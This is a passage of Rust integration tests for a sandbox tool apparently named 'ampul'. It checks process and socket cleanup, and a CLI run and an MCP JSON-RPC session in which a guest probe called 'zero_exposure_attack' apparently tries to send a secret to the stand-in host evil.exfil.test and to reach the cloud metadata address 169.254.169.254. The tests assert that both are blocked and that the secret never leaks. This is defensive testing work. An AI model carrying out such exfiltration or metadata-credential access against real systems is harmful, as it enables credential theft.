    let pgrep = Command::new("pgrep")
        .args(["-f", ampul.to_str().unwrap()])
        .output()
        .expect("pgrep ampul");
    assert!(
        !pgrep.status.success() || pgrep.stdout.is_empty(),
        "found orphan ampul processes: {}",
        String::from_utf8_lossy(&pgrep.stdout)
    );
    let mut leftover_sockets = Vec::new();
    collect_sockets(work.path(), &mut leftover_sockets);
    assert!(
        leftover_sockets.is_empty(),
        "found leftover Unix sockets: {leftover_sockets:?}"
    );
    eprintln!("[Gate A] Hygiene verified: 0 orphan processes, 0 leftover sockets");
}

fn collect_sockets(dir: &Path, out: &mut Vec<PathBuf>) {
    use std::os::unix::fs::FileTypeExt;
    if let Ok(rd) = fs::read_dir(dir) {
        for entry in rd.flatten() {
            let p = entry.path();
            if let Ok(meta) = fs::symlink_metadata(&p) {
                if meta.file_type().is_socket() {
                    out.push(p);
                } else if meta.is_dir() {
                    collect_sockets(&p, out);
                }
            }
        }
    }
}

// ============================================================================
// Gate B: CLI `ampul run --spec <ampul.yaml> --json` Zero-Exposure Adversarial Gate
// ============================================================================
#[test]
fn gate_b_cli_run_zero_exposure_end_to_end() {
    let work = devdisk_tempdir("gate-b-");
    let ampul = prepare_signed_ampul_bin(work.path());
    let probe_elf = compile_r3_probe(work.path());
    let probe_bytes = fs::read(&probe_elf).expect("read r3-probe");
    let disk_path = work.path().join("gate-b.ext4");
    build_r3_ext4(&disk_path, &probe_bytes, 64);

    let yaml_path = work.path().join("ampul.yaml");
    write_zero_exposure_yaml(&yaml_path);

    let allowed_upstream = MockLoopbackUpstream::start(Some(REAL_SECRET.to_string()));
    let evil_upstream = MockLoopbackUpstream::start(None);

    let out = Command::new(&ampul)
        .env("AMPUL_GATE_REAL_SECRET", REAL_SECRET)
        .args([
            "--json",
            "run",
            "--spec",
            yaml_path.to_str().unwrap(),
            "--disk",
            disk_path.to_str().unwrap(),
            "--persist-disk",
            "--upstream-override",
            &format!("api.allowed.test=127.0.0.1:{}", allowed_upstream.port),
            "--upstream-override",
            &format!("evil.exfil.test=127.0.0.1:{}", evil_upstream.port),
            "--",
            "/bin/r3-probe",
            "zero_exposure_attack",
        ])
        .output()
        .expect("run ampul run");

    let raw_stdout = out.stdout;
    let raw_stderr = out.stderr;
    assert!(
        out.status.success(),
        "ampul run failed (status={}):\nstdout={}\nstderr={}",
        out.status,
        String::from_utf8_lossy(&raw_stdout),
        String::from_utf8_lossy(&raw_stderr)
    );

    let bill: serde_json::Value =
        serde_json::from_slice(&raw_stdout).expect("parse RunAuditBill json");
    eprintln!(
        "[Gate B] RunAuditBill: boot_ms={} exec_ms={} blocked_l3={:?} blocked_l7={:?} injections={} redactions={}",
        bill["boot_ms"],
        bill["exec_ms"],
        bill["blocked_l3_ips"],
        bill["blocked_l7_hosts"],
        bill["allowed_injections"],
        bill["redactions"],
    );

    assert_eq!(bill["exit_code"].as_i64(), Some(0));
    assert!(bill["boot_ms"].as_u64().unwrap_or(0) > 0);
    assert!(bill["exec_ms"].as_u64().is_some());
    assert!(
        bill["blocked_l3_ips"]
            .as_array()
            .unwrap()
            .iter()
            .any(|v| v.as_str() == Some("169.254.169.254")),
        "missing 169.254.169.254 in blocked_l3_ips: {bill}"
    );
    assert!(
        bill["blocked_l7_hosts"]
            .as_array()
            .unwrap()
            .iter()
            .any(|v| v.as_str() == Some("evil.exfil.test")),
        "missing evil.exfil.test in blocked_l7_hosts: {bill}"
    );
    assert_eq!(bill["allowed_injections"].as_u64(), Some(2));
    assert!(
        bill["redactions"].as_u64().unwrap_or(0) >= 1,
        "expected redactions >= 1: {bill}"
    );
    assert_eq!(evil_upstream.hits(), 0, "evil upstream must get 0 hits");
    assert_eq!(allowed_upstream.hits(), 2, "allowed upstream must get 2 hits");
    let up_reqs = allowed_upstream.requests();
    assert_eq!(up_reqs.len(), 2);
    assert_eq!(up_reqs[0].method, "POST");
    assert_eq!(up_reqs[0].path, "/v1/responses");
    assert_eq!(up_reqs[1].method, "POST");
    assert_eq!(up_reqs[1].path, "/v1/echo-secret");
    assert!(
        up_reqs
            .iter()
            .all(|r| r.auth_header.as_deref() == Some(&format!("Bearer {REAL_SECRET}"))),
        "upstream did not receive host-injected real secret"
    );

    let guest_stdout = bill["stdout"].as_str().unwrap_or("");
    let placeholder = guest_stdout
        .lines()
        .find_map(|l| l.strip_prefix("TOKEN="))
        .expect("TOKEN= line in guest stdout");
    assert!(
        placeholder.starts_with("amp_tok_"),
        "expected random placeholder, got '{placeholder}'"
    );
    assert!(guest_stdout.contains("[REDACTED:OPENAI_API_KEY]"));

    // Full byte scans across stdout, stderr, audit_json, and guest ext4 disk!
    let stdout_hits = count_needle_in_bytes(&raw_stdout, REAL_SECRET.as_bytes());
    let stderr_hits = count_needle_in_bytes(&raw_stderr, REAL_SECRET.as_bytes());
    let audit_str = serde_json::to_string(&bill).unwrap();
    let audit_hits = count_needle_in_bytes(audit_str.as_bytes(), REAL_SECRET.as_bytes());
    let (disk_bytes, disk_hits) = count_needle_in_file(&disk_path, REAL_SECRET.as_bytes());
    let (_, disk_ph_hits) = count_needle_in_file(&disk_path, placeholder.as_bytes());

    eprintln!(
        "[Gate B] Byte scans: raw_stdout={} hits | raw_stderr={} hits | audit_json={} hits | guest_ext4({} bytes)={} hits (placeholder positive control={})",
        stdout_hits, stderr_hits, audit_hits, disk_bytes, disk_hits, disk_ph_hits
    );
    assert!(
        disk_ph_hits >= 1,
        "positive control failed: placeholder not found in guest_ext4"
    );
    assert_eq!(stdout_hits, 0, "REAL_SECRET leaked in CLI stdout!");
    assert_eq!(stderr_hits, 0, "REAL_SECRET leaked in CLI stderr!");
    assert_eq!(audit_hits, 0, "REAL_SECRET leaked in audit JSON!");
    assert_eq!(disk_hits, 0, "REAL_SECRET leaked in guest ext4 disk!");
}

// ============================================================================
// Gate C: Real `ampul mcp` Subprocess Stdio JSON-RPC 2.0 E2E Gate
// ============================================================================
#[test]
fn gate_c_mcp_stdio_jsonrpc_e2e() {
    let work = devdisk_tempdir("gate-c-");
    let ampul = prepare_signed_ampul_bin(work.path());
    let probe_elf = compile_r3_probe(work.path());
    let probe_bytes = fs::read(&probe_elf).expect("read r3-probe");
    let disk_path = work.path().join("gate-c.ext4");
    build_r3_ext4(&disk_path, &probe_bytes, 64);

    let yaml_path = work.path().join("ampul.yaml");
    write_zero_exposure_yaml(&yaml_path);

    let allowed_upstream = MockLoopbackUpstream::start(Some(REAL_SECRET.to_string()));
    let evil_upstream = MockLoopbackUpstream::start(None);

    let mcp_state = work.path().join("mcp-state");
    let mut child = Command::new(&ampul)
        .env("AMPUL_GATE_REAL_SECRET", REAL_SECRET)
        .args(["mcp", "--state-dir", mcp_state.to_str().unwrap()])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn ampul mcp");

    struct McpClient {
        stdin: Option<std::process::ChildStdin>,
        reader: BufReader<std::process::ChildStdout>,
        wire: Vec<u8>,
    }
    impl McpClient {
        fn rpc(&mut self, req: serde_json::Value) -> serde_json::Value {
            let stdin = self.stdin.as_mut().expect("stdin open");
            let line = serde_json::to_string(&req).unwrap();
            stdin.write_all(line.as_bytes()).expect("write rpc");
            stdin.write_all(b"\n").expect("write newline");
            stdin.flush().expect("flush rpc");
            let mut resp_line = String::new();
            let n = self.reader.read_line(&mut resp_line).expect("read rpc response");
            assert!(n > 0, "unexpected EOF from ampul mcp");
            self.wire.extend_from_slice(resp_line.as_bytes());
            serde_json::from_str(&resp_line)
                .unwrap_or_else(|e| panic!("invalid JSON-RPC response ({e}): {resp_line}"))
        }
        fn notify(&mut self, msg: serde_json::Value) {
            let stdin = self.stdin.as_mut().expect("stdin open");
            writeln!(stdin, "{msg}").expect("write notification");
            stdin.flush().expect("flush notification");
        }
        fn close_stdin(&mut self) {
            self.stdin.take();
        }
    }

    let mut client = McpClient {
        stdin: Some(child.stdin.take().expect("mcp stdin")),
        reader: BufReader::new(child.stdout.take().expect("mcp stdout")),
        wire: Vec::new(),
    };

    // 1. initialize
    let init_resp = client.rpc(serde_json::json!({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "initialize",
        "params": {
            "protocolVersion": "2024-11-05",
            "capabilities": {},
            "clientInfo": { "name": "gate-c-client", "version": "1.0" }
        }
    }));
    assert_eq!(init_resp["jsonrpc"], "2.0");
    assert_eq!(init_resp["id"], 1);
    assert_eq!(init_resp["result"]["serverInfo"]["name"], "ampul");
    assert!(init_resp["result"]["capabilities"]["tools"].is_object());

    // Send initialized notification (no response expected).
    client.notify(serde_json::json!({
        "jsonrpc": "2.0",
        "method": "notifications/initialized"
    }));

    // 2. tools/list
    let list_resp = client.rpc(serde_json::json!({
        "jsonrpc": "2.0",
        "id": 2,
        "method": "tools/list",
        "params": {}
    }));
    let tools = list_resp["result"]["tools"]
        .as_array()
        .expect("tools array");
    let tool_names: BTreeSet<&str> = tools
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    for expected in [
        "sandbox_run",
        "sandbox_snapshot",
        "sandbox_fanout",
        "sandbox_promote",
        "sandbox_audit",
    ] {
        assert!(
            tool_names.contains(expected),
            "MCP tools/list missing '{expected}': {tool_names:?}"
        );
    }
    eprintln!("[Gate C] MCP tools/list verified: {tool_names:?}");

    // 3. tools/call(sandbox_run) with Zero-Exposure policy
    let run_resp = client.rpc(serde_json::json!({
        "jsonrpc": "2.0",
        "id": 3,
        "method": "tools/call",
        "params": {
            "name": "sandbox_run",
            "arguments": {
                "spec_path": yaml_path.to_str().unwrap(),
                "disk_path": disk_path.to_str().unwrap(),
                "persist_disk": true,
                "command": ["/bin/r3-probe", "zero_exposure_attack"],
                "upstream_overrides": {
                    "api.allowed.test": format!("127.0.0.1:{}", allowed_upstream.port),
                    "evil.exfil.test": format!("127.0.0.1:{}", evil_upstream.port)
                }
            }
        }
    }));
    assert_eq!(run_resp["result"]["isError"], false, "sandbox_run error: {run_resp}");
    let run_text = run_resp["result"]["content"][0]["text"]
        .as_str()
        .expect("sandbox_run text");
    let run_bill: serde_json::Value =
        serde_json::from_str(run_text).expect("parse sandbox_run JSON content");
    assert_eq!(run_bill["exit_code"].as_i64(), Some(0));
    assert_eq!(run_bill["allowed_injections"].as_u64(), Some(2));
    assert!(run_bill["redactions"].as_u64().unwrap_or(0) >= 1);
    assert!(
        run_bill["blocked_l3_ips"]
            .as_array()
            .unwrap()
            .iter()
            .any(|v| v.as_str() == Some("169.254.169.254"))
    );
    assert_eq!(evil_upstream.hits(), 0);
    assert_eq!(allowed_upstream.hits(), 2);
    eprintln!(
        "[Gate C] MCP sandbox_run OK: boot_ms={} exec_ms={} injections={} redactions={}",
        run_bill["boot_ms"], run_bill["exec_ms"], run_bill["allowed_injections"], run_bill["redactions"]
    );

    // 4. tools/call(sandbox_snapshot) -> tools/call(sandbox_fanout, branches=4) -> tools/call(sandbox_promote)
    let snap_dir = work.path().join("mcp-snap");
    let snap_resp = client.rpc(serde_json::json!({
        "jsonrpc": "2.0",
        "id": 4,
        "method": "tools/call",
        "params": {
            "name": "sandbox_snapshot",
            "arguments": {
                "disk_path": disk_path.to_str().unwrap(),
                "out_dir": snap_dir.to_str().unwrap(),
                "vcpus": 2,
                "ram_mib": 64,
                "workdir": "/work",
                "warmup_command": ["/bin/r3-probe", "warmup"]
            }
        }
    }));
    assert_eq!(snap_resp["result"]["isError"], false, "sandbox_snapshot error: {snap_resp}");

    let fanout_dir = work.path().join("mcp-fanout");
    let fanout_resp = client.rpc(serde_json::json!({
        "jsonrpc": "2.0",
        "id": 5,
        "method": "tools/call",
        "params": {
            "name": "sandbox_fanout",
            "arguments": {
                "snapshot": snap_dir.to_str().unwrap(),
                "branches": 4,
                "out_dir": fanout_dir.to_str().unwrap(),
                "workdir": "/work",
                "command": ["/bin/r3-probe", "branch", "{branch}", "{index}"]
            }
        }
    }));
    assert_eq!(fanout_resp["result"]["isError"], false, "sandbox_fanout error: {fanout_resp}");
    let fanout_text = fanout_resp["result"]["content"][0]["text"]
        .as_str()
        .expect("sandbox_fanout text");
    let fanout_json: serde_json::Value =
        serde_json::from_str(fanout_text).expect("parse sandbox_fanout json");
    let branches = fanout_json["branches"].as_array().expect("branches");
    assert_eq!(branches.len(), 4);
    let mut mcp_entropies = BTreeSet::new();
    for br in branches {
        assert_eq!(br["exit_code"].as_i64(), Some(0));
        let out_s = br["stdout"].as_str().unwrap_or("");
        assert_eq!(parse_kv_field(out_s, "warm_ram"), Some("true"));
        mcp_entropies.insert(parse_kv_field(out_s, "entropy").expect("entropy").to_string());
    }
    assert_eq!(mcp_entropies.len(), 4, "MCP fanout entropy collision");
    eprintln!(
        "[Gate C] MCP sandbox_fanout (4-way warm) OK: total_wall_ms={} avg_restore_to_exec_ms={}",
        fanout_json["total_wall_ms"], fanout_json["avg_restore_to_first_exec_ms"]
    );

    // 5. tools/call(sandbox_promote)
    let promoted = work.path().join("mcp-promoted.ext4");
    let prom_resp = client.rpc(serde_json::json!({
        "jsonrpc": "2.0",
        "id": 6,
        "method": "tools/call",
        "params": {
            "name": "sandbox_promote",
            "arguments": {
                "fanout_dir": fanout_dir.to_str().unwrap(),
                "branch": "branch-1",
                "target": promoted.to_str().unwrap()
            }
        }
    }));
    assert_eq!(prom_resp["result"]["isError"], false, "sandbox_promote error: {prom_resp}");
    assert!(promoted.is_file());

    // 6. tools/call(sandbox_audit)
    let audit_resp = client.rpc(serde_json::json!({
        "jsonrpc": "2.0",
        "id": 7,
        "method": "tools/call",
        "params": {
            "name": "sandbox_audit",
            "arguments": {}
        }
    }));
    assert_eq!(audit_resp["result"]["isError"], false, "sandbox_audit error: {audit_resp}");
    let audit_text = audit_resp["result"]["content"][0]["text"]
        .as_str()
        .expect("sandbox_audit text");
    let audit_json: serde_json::Value =
        serde_json::from_str(audit_text).expect("parse sandbox_audit json");
    assert!(
        audit_json["total_allowed_injections"].as_u64().unwrap_or(0) >= 2,
        "audit ledger missing injections: {audit_json}"
    );
    assert!(
        audit_json["total_redactions"].as_u64().unwrap_or(0) >= 1,
        "audit ledger missing redactions: {audit_json}"
    );

    // 7. Close stdin -> assert graceful exit (code 0) within 3 seconds & zero secret leaks!
    client.close_stdin();
    let all_wire_responses = client.wire;
    let wait_t0 = Instant::now();
    let exit_status = loop {
        if let Some(st) = child.try_wait().expect("try_wait mcp") {
            break st;
        }
        assert!(
            wait_t0.elapsed() < Duration::from_secs(3),
            "ampul mcp did not exit cleanly after stdin EOF!"
        );
        std::thread::sleep(Duration::from_millis(10));
    };
    let mut stderr_bytes = Vec::new();
    if let Some(mut se) = child.stderr.take() {
        let _ = se.read_to_end(&mut stderr_bytes);
    }
    assert!(
        exit_status.success(),
        "ampul mcp exited with {exit_status}, stderr={}",
        String::from_utf8_lossy(&stderr_bytes)
    );

    let wire_hits = count_needle_in_bytes(&all_wire_responses, REAL_SECRET.as_bytes());
    let stderr_hits = count_needle_in_bytes(&stderr_bytes, REAL_SECRET.as_bytes());
    let (_, disk_hits) = count_needle_in_file(&disk_path, REAL_SECRET.as_bytes());
    assert_eq!(wire_hits, 0, "REAL_SECRET leaked in MCP JSON-RPC responses!");
    assert_eq!(stderr_hits, 0, "REAL_SECRET leaked in MCP stderr!");
    assert_eq!(disk_hits, 0, "REAL_SECRET leaked in guest ext4 disk!");
    eprintln!(
        "[Gate C] MCP graceful exit OK ({} ms) | real_secret_hits: wire=0 stderr=0 disk=0",
        wait_t0.elapsed().as_millis()
    );
}
